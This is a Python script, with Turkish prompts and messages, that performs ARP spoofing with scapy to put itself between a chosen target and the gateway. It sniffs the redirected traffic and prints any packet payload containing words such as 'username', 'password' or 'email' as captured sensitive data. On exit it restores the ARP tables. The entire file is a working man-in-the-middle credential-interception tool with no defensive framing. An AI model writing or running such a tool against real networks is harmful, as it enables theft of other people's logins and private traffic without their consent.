import scapy.all as scapy
import time
import art
import threading
from colorama import Fore, init

init(autoreset=True)

def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=False)[0]
    return answered_list[0][1].hwsrc if answered_list else None

def spoof(target_ip, target_mac, spoof_ip):
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.send(packet, verbose=False)

def restore(destination_ip, source_ip):
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    if destination_mac and source_mac:
        packet = scapy.ARP(op=2, pdst=destination_ip, hwdst=destination_mac, psrc=source_ip, hwsrc=source_mac)
        scapy.send(packet, count=4, verbose=False)

def process_sniffed_packet(packet):
    if packet.haslayer(scapy.Raw):
        load = str(packet[scapy.Raw].load)
        keywords = ["username", "user", "password", "pass", "login", "email"]
        for keyword in keywords:
            if keyword in load:
                print(Fore.RED + f"\n[!] Hassas Veri Yakalandı: {load}\n")

def start_sniffing(interface):
    scapy.sniff(iface=interface, store=False, prn=process_sniffed_packet)

print(Fore.GREEN + art.text2art("Arp Spoofer", font="tarty1"))

target_ip = input(Fore.YELLOW + "Hedef IP: ")
gateway_ip = input(Fore.YELLOW + "Modem IP: ")
interface = input(Fore.YELLOW + "Arayüz (Örn: eth0): ")

try:
    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)
    
    if not target_mac or not gateway_mac:
        print(Fore.RED + "[-] MAC adresleri alınamadı. Çıkılıyor.")
        exit()

    sniff_thread = threading.Thread(target=start_sniffing, args=(interface,))
    sniff_thread.daemon = True
    sniff_thread.start()

    print(Fore.CYAN + "[*] Sniffer aktif...")
    while True:
        spoof(target_ip, target_mac, gateway_ip)
        spoof(gateway_ip, gateway_mac, target_ip)
        time.sleep(2)

except KeyboardInterrupt:
    print(Fore.RED + "\n\n[-] Durduruluyor. Sistem geri yükleniyor...")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)
    print(Fore.GREEN + "[+] Temizlendi.")